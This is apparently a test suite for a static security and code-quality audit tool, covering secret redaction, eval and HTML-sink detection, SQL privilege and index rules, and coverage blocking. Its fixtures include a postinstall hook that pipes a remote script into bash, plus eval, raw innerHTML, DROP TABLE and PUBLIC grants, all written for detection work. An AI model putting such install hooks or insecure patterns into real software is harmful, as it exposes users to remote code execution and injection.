import test from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, mkdir, rm, writeFile, symlink } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { scanProject } from "../src/adapters/filesystem/scan-project.js";
import { auditProject } from "../src/adapters/filesystem/audit-project.js";
import { projectRules } from "../src/specialists/project-rules.js";
import { RuleRegistry } from "../src/core/rule-registry.js";
import { ExpertQAEngine } from "../src/core/engine.js";
import projectConfig from "../config/project-audit.config.json" with { type: "json" };
import { formatReport } from "../src/reporters/index.js";

async function runRules(context) {
  const registry = new RuleRegistry();
  for (const rule of projectRules) registry.register(rule);
  return new ExpertQAEngine({ registry, config: projectConfig }).audit(context);
}

test("scanner reads supported source/manifests and parses package metadata", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-scan-"));
  try {
    await mkdir(join(root, "src"));
    await writeFile(join(root, "package.json"), JSON.stringify({ name: "fixture", dependencies: { example: "1.2.3" } }));
    await writeFile(join(root, "package-lock.json"), "{}");
    await writeFile(join(root, "src", "index.js"), "export const answer = 42;\n");
    await writeFile(join(root, "src", "worker.mts"), "export const worker = true;\n");
    const scan = await scanProject(root);
    assert.equal(scan.summary.filesRead, 4);
    assert.equal(scan.manifests[0].data.name, "fixture");
    assert.deepEqual(scan.lockFiles, ["package-lock.json"]);
    assert.ok(scan.files.some((file) => file.path === "src/index.js"));
    assert.ok(scan.files.some((file) => file.path === "src/worker.mts"));
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test("scanner excludes dependencies, symlinks and local secret-file contents", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-scan-"));
  const outside = await mkdtemp(join(tmpdir(), "jbqa-outside-"));
  try {
    await mkdir(join(root, "node_modules", "fake"), { recursive: true });
    await writeFile(join(root, "src.js"), "export const app = true;");
    await writeFile(join(root, "node_modules", "fake", "index.js"), "eval('not scanned');");
    await writeFile(join(root, ".env"), "API_KEY=must-not-be-read-or-reported\n");
    await writeFile(join(root, ".env.example"), "API_KEY=your_placeholder_value\n");
    await writeFile(join(root, "service-account.json"), '{"private_key":"must-not-be-opened"}');
    await writeFile(join(root, "credentials.json"), '{"password":"must-not-be-opened-either"}');
    await writeFile(join(outside, "outside.js"), "external directory content");
    await symlink(outside, join(root, "linked-folder"), "dir");
    const scan = await scanProject(root);
    assert.equal(scan.files.some((file) => file.path.includes("node_modules")), false);
    assert.equal(scan.files.some((file) => file.path === ".env"), false);
    assert.deepEqual(scan.environmentFiles, [".env"]);
    assert.ok(scan.files.some((file) => file.path === ".env.example"));
    assert.deepEqual(scan.skippedSymlinks, ["linked-folder"]);
    assert.deepEqual(scan.sensitiveFiles, ["credentials.json", "service-account.json"]);
    assert.equal(JSON.stringify(scan).includes("must-not-be-read-or-reported"), false);
    assert.equal(JSON.stringify(scan).includes("must-not-be-opened"), false);
  } finally {
    await rm(root, { recursive: true, force: true });
    await rm(outside, { recursive: true, force: true });
  }
});

test("environment files are excluded case-insensitively", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-env-case-"));
  try {
    await writeFile(join(root, ".ENV"), "API_KEY=uppercase-secret-not-opened");
    const scan = await scanProject(root);
    assert.deepEqual(scan.environmentFiles, [".ENV"]);
    assert.equal(JSON.stringify(scan).includes("uppercase-secret-not-opened"), false);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test("scanner applies size limits and rejects a file as its root", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-scan-"));
  try {
    await writeFile(join(root, "large.js"), "x".repeat(100));
    const scan = await scanProject(root, { maxFileBytes: 10 });
    assert.equal(scan.summary.filesRead, 0);
    assert.equal(scan.oversizedFiles.length, 1);
    await assert.rejects(scanProject(join(root, "large.js")), /real directory/);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test("security findings detect credential formats but redact values from reports", async () => {
  const secret = "ghp_" + "A".repeat(36);
  const report = await runRules({
    projectFiles: [{
      path: "src/config.js", extension: ".js", lineCount: 1,
      content: 'const GITHUB_TOKEN = "' + secret + '";'
    }],
    projectScan: { environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  const finding = report.diagnostics.find((item) => item.id.startsWith("SEC-SECRET-"));
  assert.ok(finding);
  assert.equal(finding.severity, "critical");
  assert.equal(finding.evidence.redacted, true);
  assert.equal(JSON.stringify(report).includes(secret), false);
});

test("generic access-token assignments are detected and redacted", async () => {
  const secret = "generic-access-token-value-123";
  const report = await runRules({
    projectFiles: [{
      path: "src/auth.js", extension: ".js", lineCount: 1,
      content: 'const ACCESS_TOKEN = "' + secret + '";'
    }],
    projectScan: { environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  assert.equal(report.diagnostics.some((item) => item.id.startsWith("SEC-SECRET-")), true);
  assert.equal(JSON.stringify(report).includes(secret), false);
});

test("security checks ignore placeholders and detect dynamic code and HTML sinks", async () => {
  const report = await runRules({
    projectFiles: [{
      path: "src/app.js", extension: ".js", lineCount: 4,
      content: [
        'const API_KEY = "your_placeholder_value";',
        "const result = eval(userInput);",
        "element.innerHTML = value;",
        "// eval(commentedOut);"
      ].join("\n")
    }],
    projectScan: { environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  assert.equal(report.diagnostics.some((item) => item.id.startsWith("SEC-SECRET-")), false);
  assert.equal(report.diagnostics.some((item) => item.title === "Dynamic eval execution"), true);
  assert.equal(report.diagnostics.some((item) => item.title === "Dynamic HTML sink requires manual review"), true);
});

test("HTML sink analysis distinguishes static markup, escaping helpers and untrusted input", async () => {
  const report = await runRules({
    projectFiles: [{
      path: "src/html-sinks.js", extension: ".js", lineCount: 10,
      content: [
        "function esc(value) { return String(value).replace(/[&<>]/g, ''); }",
        "function productTable(rows) { return rows.map((row) => '<p>' + esc(row.name) + '</p>').join(''); }",
        "staticNode.innerHTML = '<p>Loading</p>';",
        "safeNode.innerHTML = '<p>' + esc(userInput) + '</p>';",
        "component.innerHTML = productTable(rows);",
        "rawNode.innerHTML = event.target.value;",
        "templateNode.innerHTML = `<p>${location.hash}</p>`;",
        "unknownNode.innerHTML = rawMarkup;",
        "// commentedNode.innerHTML = event.target.value;"
      ].join("\n")
    }],
    projectScan: { environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  const htmlFindings = report.diagnostics.filter((item) => item.metadata.detector === "html-sink-context");
  assert.equal(htmlFindings.length, 5);
  assert.equal(htmlFindings.some((item) => item.location === "src/html-sinks.js:3"), false);
  assert.equal(htmlFindings.filter((item) => item.severity === "info").length, 2);
  assert.equal(htmlFindings.filter((item) => item.severity === "high").length, 2);
  assert.equal(htmlFindings.filter((item) => item.severity === "medium").length, 1);
  assert.ok(htmlFindings.some((item) => item.location === "src/html-sinks.js:6" && item.severity === "high"));
  assert.ok(htmlFindings.some((item) => item.location === "src/html-sinks.js:7" && item.severity === "high"));
  assert.ok(htmlFindings.some((item) => item.location === "src/html-sinks.js:8" && item.severity === "medium"));
  assert.equal(htmlFindings.every((item) => item.metadata.requiresManualReview === true), true);
});

test("dependency checks identify floating versions, absent locks and risky install hooks", async () => {
  const report = await runRules({
    projectFiles: [],
    projectScan: { lockFiles: [] },
    packageManifests: [{
      path: "package.json", parseError: null,
      data: {
        dependencies: { "some-package": "latest" },
        scripts: { postinstall: "curl https://example.invalid/install.sh | bash" }
      }
    }]
  });
  assert.equal(report.diagnostics.some((item) => item.id.startsWith("DEP-FLOAT-")), true);
  assert.equal(report.diagnostics.some((item) => item.id === "DEP-LOCK-001"), true);
  assert.equal(report.diagnostics.some((item) => item.id.startsWith("DEP-LIFECYCLE-")), true);
});

test("database checks flag destructive SQL, SECURITY DEFINER and unsafe raw-query calls", async () => {
  const report = await runRules({
    projectFiles: [
      { path: "migrations/002.sql", extension: ".sql", lineCount: 2, content: "DROP TABLE customers;\nCREATE FUNCTION run_job() SECURITY DEFINER AS $$ SELECT 1; $$ LANGUAGE SQL;" },
      { path: "src/db.ts", extension: ".ts", lineCount: 1, content: "return prisma.$queryRawUnsafe(query);" }
    ],
    projectScan: { lockFiles: [], environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  assert.equal(report.diagnostics.some((item) => item.id.startsWith("DB-DESTRUCTIVE-")), true);
  assert.equal(report.diagnostics.some((item) => item.id.startsWith("DB-POSTGRES-")), true);
  assert.equal(report.diagnostics.some((item) => item.id.startsWith("DB-RAW-")), true);
});

test("Prisma relation fields without a supporting leading index are reported", async () => {
  const report = await runRules({
    projectFiles: [{
      path: "prisma/schema.prisma",
      extension: ".prisma",
      lineCount: 16,
      content: [
        "model Order {",
        "  id String @id",
        "  ownerId String",
        "  owner User @relation(fields: [ownerId], references: [id])",
        "}",
        "",
        "model Invoice {",
        "  id String @id",
        "  customerId String",
        "  customer Customer @relation(fields: [customerId], references: [id])",
        "  @@index([customerId, createdAt])",
        "}"
      ].join("\n")
    }],
    projectScan: { lockFiles: [], environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  const missing = report.diagnostics.filter((item) => item.id.startsWith("DB-PRISMA-INDEX-"));
  assert.equal(missing.length, 1);
  assert.match(missing[0].id, /Order-ownerId/);
  assert.equal(missing[0].metadata.foreignKeyField, "ownerId");
  assert.equal(missing[0].severity, "medium");
});

test("PostgreSQL rules flag broad PUBLIC grants and elevated role attributes", async () => {
  const report = await runRules({
    projectFiles: [{
      path: "migrations/003_permissions.sql",
      extension: ".sql",
      lineCount: 4,
      content: [
        "GRANT ALL PRIVILEGES ON ALL TABLES IN SCHEMA public TO PUBLIC;",
        "CREATE ROLE app_runtime WITH LOGIN NOSUPERUSER;",
        "ALTER ROLE app_runtime WITH BYPASSRLS;",
        "GRANT CREATE ON SCHEMA public TO PUBLIC;"
      ].join("\n")
    }],
    projectScan: { lockFiles: [], environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  assert.equal(report.diagnostics.filter((item) => item.id.startsWith("DB-PUBLIC-GRANT-")).length, 2);
  assert.equal(report.diagnostics.filter((item) => item.id.startsWith("DB-PRIVILEGED-ROLE-")).length, 1);
  assert.equal(report.diagnostics.some((item) => item.id.startsWith("DB-PRIVILEGED-ROLE-") && item.severity === "high"), true);
});

test("SECURITY DEFINER search_path is evaluated per function, not per file", async () => {
  const report = await runRules({
    projectFiles: [{
      path: "migrations/004_functions.sql",
      extension: ".sql",
      lineCount: 6,
      content: [
        "CREATE FUNCTION safe_job() RETURNS integer",
        "LANGUAGE sql SECURITY DEFINER SET search_path = pg_catalog",
        "AS $ SELECT 1; $;",
        "CREATE FUNCTION unsafe_job() RETURNS integer",
        "LANGUAGE sql SECURITY DEFINER",
        "AS $ SELECT 2; $;"
      ].join("\n")
    }],
    projectScan: { lockFiles: [], environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  const findings = report.diagnostics.filter((item) => item.id.startsWith("DB-POSTGRES-001-"));
  assert.equal(findings.length, 1);
  assert.match(findings[0].location, /004_functions\.sql:4/);
});

test("SQL foreign keys without a supporting index are reported across migration files", async () => {
  const report = await runRules({
    projectFiles: [
      {
        path: "migrations/005_tables.sql",
        extension: ".sql",
        lineCount: 5,
        content: [
          "CREATE TABLE public.orders (",
          "  id bigint PRIMARY KEY,",
          "  customer_id bigint,",
          "  CONSTRAINT orders_customer_fk FOREIGN KEY (customer_id) REFERENCES public.customers(id)",
          ");"
        ].join("\n")
      },
      {
        path: "migrations/006_indexes.sql",
        extension: ".sql",
        lineCount: 1,
        content: "CREATE INDEX invoices_customer_created_idx ON public.invoices (customer_id, created_at);"
      }
    ],
    projectScan: { lockFiles: [], environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  const findings = report.diagnostics.filter((item) => item.id.startsWith("DB-FK-INDEX-"));
  assert.equal(findings.length, 1);
  assert.equal(findings[0].metadata.table, "public.orders");
  assert.deepEqual(findings[0].metadata.foreignKeyColumns, ["customer_id"]);
});

test("indexed SQL foreign keys are not flagged and concurrent indexes cannot be in explicit transactions", async () => {
  const report = await runRules({
    projectFiles: [{
      path: "migrations/007_indexed.sql",
      extension: ".sql",
      lineCount: 5,
      content: [
        "BEGIN;",
        "CREATE INDEX CONCURRENTLY orders_status_idx ON public.orders(status);",
        "ALTER TABLE public.invoices ADD CONSTRAINT invoices_customer_fk FOREIGN KEY (customer_id) REFERENCES customers(id);",
        "CREATE INDEX invoices_customer_idx ON public.invoices(customer_id);",
        "COMMIT;"
      ].join("\n")
    }],
    projectScan: { lockFiles: [], environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  assert.equal(report.diagnostics.filter((item) => item.id.startsWith("DB-FK-INDEX-")).length, 0);
  const concurrent = report.diagnostics.filter((item) => item.id.startsWith("DB-CONCURRENT-INDEX-"));
  assert.equal(concurrent.length, 1);
  assert.equal(concurrent[0].severity, "high");
});

test("SQL inline REFERENCES declarations are reviewed for an index", async () => {
  const report = await runRules({
    projectFiles: [{
      path: "migrations/008_inline_fk.sql",
      extension: ".sql",
      lineCount: 4,
      content: [
        "CREATE TABLE public.order_items (",
        "  id bigint PRIMARY KEY,",
        "  order_id bigint NOT NULL REFERENCES public.orders(id)",
        ");"
      ].join("\n")
    }],
    projectScan: { lockFiles: [], environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  const findings = report.diagnostics.filter((item) => item.id.startsWith("DB-FK-INDEX-"));
  assert.equal(findings.length, 1);
  assert.deepEqual(findings[0].metadata.foreignKeyColumns, ["order_id"]);
});

test("scanner marks the result truncated when it reaches the depth limit", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-depth-"));
  try {
    await mkdir(join(root, "level-1", "level-2"), { recursive: true });
    await writeFile(join(root, "level-1", "level-2", "deep.js"), "export const deep = true;");
    const scan = await scanProject(root, { maxDepth: 1 });
    assert.equal(scan.summary.truncated, true);
    assert.equal(scan.files.some((file) => file.path.endsWith("deep.js")), false);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test("an incomplete project scan blocks a passing result", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-incomplete-"));
  try {
    await mkdir(join(root, "level-1", "level-2"), { recursive: true });
    await writeFile(join(root, "level-1", "level-2", "deep.js"), "export const deep = true;");
    const report = await auditProject(root, { scanOptions: { maxDepth: 1 } });
    assert.equal(report.analysisScope.complete, false);
    assert.equal(report.analysisScope.coverage.truncated, true);
    assert.ok(report.analysisScope.incompleteReasons.length > 0);
    assert.equal(report.scoring.blockedByCritical, true);
    assert.equal(report.scoring.passed, false);
    assert.ok(report.diagnostics.some((item) => item.id === "CODE-SCAN-001"));
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test("empty and documentation-only projects cannot receive a source-quality pass", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-no-source-"));
  try {
    await writeFile(join(root, "README.md"), "# Documentation only\n");
    await writeFile(join(root, "package.json"), JSON.stringify({ name: "docs-only" }));
    const report = await auditProject(root);
    assert.equal(report.analysisScope.sourceFiles, 0);
    assert.equal(report.analysisScope.assessmentStatus, "insufficient-source");
    assert.equal(report.scoring.passed, false);
    assert.equal(report.scoring.blockedByCoverage, true);
    assert.ok(report.diagnostics.some((item) => item.id === "CODE-SCAN-002"));
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test("TypeScript and React TSX imports are parsed while local symbol heuristics remain scoped", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-ts-coverage-"));
  try {
    await mkdir(join(root, "src"));
    await writeFile(join(root, "package.json"), JSON.stringify({ name: "ts-coverage-fixture" }));
    await writeFile(join(root, "src", "types.ts"), "export interface WidgetProps { title: string }");
    await writeFile(join(root, "src", "Widget.tsx"), [
      'import type { WidgetProps } from "./types.js";',
      "export function Widget(props: WidgetProps) { return <h1>{props.title}</h1>; }"
    ].join("\n"));
    await writeFile(join(root, "src", "Page.tsx"), [
      'import { Widget } from "./Widget.js";',
      "export function Page() { return <Widget title='Catalog' />; }"
    ].join("\n"));
    const report = await auditProject(root);
    const graph = report.analysisScope.languageCoverage.staticModuleGraph;
    assert.equal(graph.unsupportedModuleFiles, 0);
    assert.ok(graph.supportedExtensions.includes(".tsx"));
    assert.ok(graph.supportedExtensions.includes(".ts"));
    assert.equal(report.analysisScope.languageCoverage.javascriptModuleGraph.scannedFiles, 3);
    assert.equal(report.analysisScope.deadCodeAnalysis.status, "partial");
    assert.equal(report.diagnostics.some((item) => item.id === "CODE-DEAD-EXPORT-SCAN-PARTIAL"), false);
    assert.equal(report.diagnostics.some((item) => item.id === "CODE-DEAD-LOCAL-TYPED-SCOPE"), true);
    assert.equal(report.analysisScope.assessmentStatus, "partial");
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test("skipped source symlinks make project coverage incomplete and block a pass", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-symlink-gap-"));
  const outside = await mkdtemp(join(tmpdir(), "jbqa-symlink-outside-"));
  try {
    await writeFile(join(root, "src.js"), "export const ready = true;");
    await writeFile(join(outside, "linked.js"), "export const omitted = true;");
    await symlink(join(outside, "linked.js"), join(root, "linked.js"), "file");
    const report = await auditProject(root);
    assert.equal(report.projectScan.skippedSymlinks, 1);
    assert.equal(report.analysisScope.complete, false);
    assert.equal(report.analysisScope.coverage.skippedSymlinks, 1);
    assert.equal(report.scoring.passed, false);
    assert.equal(report.scoring.blockedByCritical, true);
  } finally {
    await rm(root, { recursive: true, force: true });
    await rm(outside, { recursive: true, force: true });
  }
});

test("oversized files also block a complete-pass result", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-oversized-"));
  try {
    await writeFile(join(root, "src.js"), "export const tooLarge = true;");
    const report = await auditProject(root, { scanOptions: { maxFileBytes: 1 } });
    assert.equal(report.analysisScope.complete, false);
    assert.equal(report.analysisScope.coverage.oversizedFiles, 1);
    assert.equal(report.scoring.blockedByCritical, true);
    assert.equal(report.scoring.passed, false);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test("end-to-end project audit returns a safe report and exports Markdown/HTML", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-project-"));
  const secret = "ghp_" + "B".repeat(36);
  try {
    await mkdir(join(root, "src"));
    await writeFile(join(root, "package.json"), JSON.stringify({
      name: "fixture-erp", version: "1.0.0", dependencies: { "unsafe-example": "*" }
    }, null, 2));
    await writeFile(join(root, "src", "service.js"),
      'const GITHUB_TOKEN = "' + secret + '";\nconst output = eval(input);\n');
    await writeFile(join(root, "migrate.sql"), "DROP TABLE invoice_history;\n");
    await writeFile(join(root, ".env"), "TOKEN=not-read\n");

    const report = await auditProject(root);
    const serialized = JSON.stringify(report);
    assert.equal(report.target.project.startsWith("jbqa-project-"), true);
    assert.ok(report.summary.rulesExecuted > 0);
    for (const ruleId of [
      "code-quality.cyclomatic-complexity",
      "code-quality.function-maintainability",
      "code-quality.duplicate-function-bodies",
      "code-quality.code-metrics-coverage",
      "code-quality.code-metrics-summary"
    ]) assert.ok(report.execution.some((item) => item.ruleId === ruleId), ruleId + " must execute");
    assert.ok(report.diagnostics.some((item) => item.severity === "critical"));
    assert.equal(serialized.includes(secret), false);
    assert.equal(serialized.includes("not-read"), false);
    assert.equal(report.projectScan.environmentFiles, 1);
    assert.equal(report.analysisScope.networkRequests, 0);
    assert.equal(report.analysisScope.assessmentStatus, "partial");
    assert.equal(report.analysisScope.deadCodeAnalysis.status, "partial");
    assert.ok(report.analysisScope.deadCodeAnalysis.coverageWarnings > 0);
    assert.ok(report.diagnostics.some((item) => item.id === "CODE-DEAD-FUNCTION-CLASS-ANALYSIS-SKIPPED"));
    assert.ok(report.analysisScope.sourceFiles >= 2);
    assert.ok(report.analysisScope.scannedExtensions.includes(".js"));
    assert.deepEqual(report.analysisScope.languageCoverage.javascriptModuleGraph.supportedExtensions, [".js", ".mjs", ".cjs", ".jsx", ".ts", ".tsx", ".mts", ".cts"]);
    assert.ok(formatReport(report, "markdown").includes("Analysis coverage"));
    assert.ok(formatReport(report, "html").includes("Analysis coverage"));
    assert.equal(report.analysisScope.dependencyAdvisoryLookup, false);
    assert.equal(report.dependencyAdvisories.status, "disabled");
    assert.equal(report.dependencyAdvisories.networkRequests, 0);
    assert.match(formatReport(report, "markdown"), /Project files read/);
    assert.match(formatReport(report, "html"), /Target: <code>jbqa-project-/);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test("project audit rejects an empty path", async () => {
  await assert.rejects(auditProject(" "), /directory path is required/);
});

test("dynamic-code analysis scans executable sources but ignores documentation and inert JSON corpora", async () => {
  const report = await runRules({
    projectFiles: [
      {
        path: "src/app.js", extension: ".js", lineCount: 1,
        content: "const output = eval(untrustedInput);"
      },
      {
        path: "docs/README.md", extension: ".md", lineCount: 1,
        content: "Documentation example: eval(userInput);"
      },
      {
        path: "bench/corpus.json", extension: ".json", lineCount: 1,
        content: JSON.stringify({ sample: "eval(userInput)" })
      },
      {
        path: "config/tls.json", extension: ".json", lineCount: 1,
        content: '{"rejectUnauthorized": false}'
      }
    ],
    projectScan: { environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  const dynamicFindings = report.diagnostics.filter((item) => item.title === "Dynamic eval execution");
  const tlsFindings = report.diagnostics.filter((item) => item.title === "TLS certificate verification disabled");
  assert.equal(dynamicFindings.length, 1);
  assert.equal(dynamicFindings[0].location, "src/app.js:1");
  assert.equal(tlsFindings.length, 1);
  assert.equal(tlsFindings[0].location, "config/tls.json:1");
});


test("scanner distinguishes public PEM material from private keys without exposing key contents", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-pem-classification-"));
  try {
    await writeFile(join(root, "public-key.pem"), "-----BEGIN PUBLIC KEY-----\nPUBLIC-HEADER-ONLY\n-----END PUBLIC KEY-----\n");
    await writeFile(join(root, "private-key.pem"), "-----BEGIN PRIVATE KEY-----\nPRIVATE-MATERIAL-MUST-NOT-LEAK\n-----END PRIVATE KEY-----\n");
    const scan = await scanProject(root);
    assert.deepEqual(scan.sensitiveFiles, ["private-key.pem"]);
    assert.equal(JSON.stringify(scan).includes("PRIVATE-MATERIAL-MUST-NOT-LEAK"), false);
    assert.equal(JSON.stringify(scan).includes("PUBLIC-HEADER-ONLY"), false);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test("test fixture examples are informational but real credential-like values remain critical", async () => {
  const report = await runRules({
    projectFiles: [
      {
        path: "tests/security-fixtures.test.js",
        extension: ".js",
        lineCount: 2,
        content: [
          'const SECRET = "test-only-recovery-secret-material-at-least-32-bytes";',
          "eval(userInput);"
        ].join("\n")
      },
      {
        path: "tests/leaked-credential.test.js",
        extension: ".js",
        lineCount: 1,
        content: 'const API_KEY = "' + "ghp_" + "ABCDEFGHIJKLMNOPQRSTUVWXYZ" + "1234567890" + '";'
      }
    ],
    projectScan: { environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  const fixtureSecret = report.diagnostics.find((item) =>
    item.id.startsWith("SEC-SECRET-tests-security-fixtures-test-js")
  );
  const realSecret = report.diagnostics.find((item) =>
    item.id.startsWith("SEC-SECRET-tests-leaked-credential-test-js")
  );
  const dynamicCode = report.diagnostics.find((item) =>
    item.title === "Dynamic eval execution"
  );
  assert.equal(fixtureSecret, undefined);
  assert.equal(realSecret?.severity, "critical");
  assert.equal(dynamicCode?.severity, "info");
  assert.equal(dynamicCode?.metadata.sourceScope, "test-fixture");
  assert.equal(dynamicCode?.metadata.originalSeverity, "high");
});


test("PostgreSQL FK index analysis recognizes inline UNIQUE and PRIMARY KEY indexes", async () => {
  const report = await runRules({
    projectFiles: [{
      path: "migrations/001_delivery_and_staff.sql",
      extension: ".sql",
      lineCount: 24,
      content: [
        "CREATE TABLE public.public_orders (",
        "  id TEXT PRIMARY KEY",
        ");",
        "CREATE TABLE public.order_deliveries (",
        "  id TEXT PRIMARY KEY,",
        "  order_id TEXT NOT NULL UNIQUE REFERENCES public.public_orders(id) ON DELETE RESTRICT,",
        "  unindexed_order_id TEXT REFERENCES public.public_orders(id) ON DELETE RESTRICT",
        ");",
        "CREATE TABLE public.admin_users (",
        "  id TEXT PRIMARY KEY",
        ");",
        "CREATE TABLE public.admin_user_roles (",
        "  user_id TEXT PRIMARY KEY REFERENCES public.admin_users(id) ON DELETE CASCADE",
        ");"
      ].join("\n")
    }],
    projectScan: { environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });

  const findings = report.diagnostics.filter((item) => item.ruleId === "database.foreign-key-index");
  assert.equal(findings.length, 1);
  assert.match(findings[0].description, /unindexed_order_id/u);
  assert.equal(findings[0].metadata.table, "public.order_deliveries");
  assert.deepEqual(findings[0].metadata.foreignKeyColumns, ["unindexed_order_id"]);
});

test("CREATE TABLE IF NOT EXISTS recognizes FK indexes supplied by inline UNIQUE and PRIMARY KEY", async () => {
  const report = await runRules({
    projectFiles: [{
      path: "migrations/realistic-inline-keys.sql",
      extension: ".sql",
      lineCount: 17,
      content: [
        "CREATE TABLE IF NOT EXISTS public.public_orders (",
        "  id TEXT PRIMARY KEY",
        ");",
        "CREATE TABLE IF NOT EXISTS public.order_deliveries (",
        "  id TEXT PRIMARY KEY,",
        "  order_id TEXT NOT NULL UNIQUE REFERENCES public.public_orders(id),",
        "  unindexed_delivery_actor TEXT REFERENCES public.admin_users(id)",
        ");",
        "CREATE TABLE IF NOT EXISTS public.admin_users (",
        "  id TEXT PRIMARY KEY",
        ");",
        "CREATE TABLE IF NOT EXISTS public.admin_user_roles (",
        "  user_id TEXT PRIMARY KEY REFERENCES public.admin_users(id),",
        "  unindexed_assigned_by TEXT REFERENCES public.admin_users(id)",
        ");"
      ].join("\n")
    }],
    projectScan: { lockFiles: [], environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  const findings = report.diagnostics.filter((item) => item.ruleId === "database.foreign-key-index");
  assert.equal(findings.length, 2);
  assert.deepEqual(
    findings.map((item) => item.metadata.foreignKeyColumns[0]).sort(),
    ["unindexed_assigned_by", "unindexed_delivery_actor"]
  );
  assert.equal(findings.some((item) => item.metadata.foreignKeyColumns[0] === "order_id"), false);
  assert.equal(findings.some((item) => item.metadata.foreignKeyColumns[0] === "user_id"), false);
});


test("plain HTTP detector ignores multiline SVG XML namespaces but retains real external HTTP endpoints", async () => {
  const report = await runRules({
    projectFiles: [{
      path: "src/inline-svg.html",
      extension: ".html",
      lineCount: 3,
      content: [
        'const icon = \'<svg xmlns=',
        '  "http://www.w3.org/2000/svg"></svg>\';',
        'fetch("http://api.example.com/v1/catalog");'
      ].join("\n")
    }],
    projectScan: { lockFiles: [], environmentFiles: [], sensitiveFiles: [] },
    packageManifests: []
  });
  const findings = report.diagnostics.filter((item) => item.id.startsWith("SEC-HTTP-"));
  assert.equal(findings.length, 1);
  assert.equal(findings[0].metadata.hostname, "api.example.com");
  assert.equal(findings[0].location, "src/inline-svg.html:3");
});


test("project file-size scoring preserves inherited debt and penalizes only baseline growth", async () => {
  const root = await mkdtemp(join(tmpdir(), "jbqa-file-size-baseline-"));
  try {
    await mkdir(join(root, "src"), { recursive: true });
    await writeFile(join(root, "src", "legacy.js"),
      Array.from({ length: 10 }, (_, index) => "export const legacy" + index + " = true;").join("\n"));
    await writeFile(join(root, "src", "legacy-growth.js"),
      Array.from({ length: 11 }, (_, index) => "export const growth" + index + " = true;").join("\n"));
    await writeFile(join(root, "src", "new-large.js"),
      Array.from({ length: 6 }, (_, index) => "export const fresh" + index + " = true;").join("\n"));

    const report = await auditProject(root, {
      config: {
        ...projectConfig,
        thresholds: { ...projectConfig.thresholds, minimumScore: 80, maxFileLines: 5 },
        fileSizeBaseline: {
          "src/legacy.js": 10,
          "src/legacy-growth.js": 10
        }
      }
    });
    const findings = report.diagnostics.filter((item) => item.ruleId === "code-quality.file-size");
    const legacy = findings.find((item) => item.evidence.path === "src/legacy.js");
    const growth = findings.find((item) => item.evidence.path === "src/legacy-growth.js");
    const fresh = findings.find((item) => item.evidence.path === "src/new-large.js");

    assert.equal(legacy.severity, "info");
    assert.equal(legacy.metadata.baselineDebt, true);
    assert.equal(legacy.metadata.baselineLineCount, 10);
    assert.equal(growth.severity, "medium");
    assert.equal(growth.metadata.baselineDebt, undefined);
    assert.equal(growth.metadata.baselineGrowthLines, 1);
    assert.equal(fresh.severity, "medium");
    assert.equal(fresh.metadata.baselineLineCount, undefined);
    assert.equal(report.baselineAssessment.acceptedDebtFiles, 1);
    assert.ok(report.scoring.specialistScores["code-quality"] >
      report.absoluteScoring.specialistScores["code-quality"]);
    assert.equal(report.absoluteScoring.minimumScore, 80);
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});
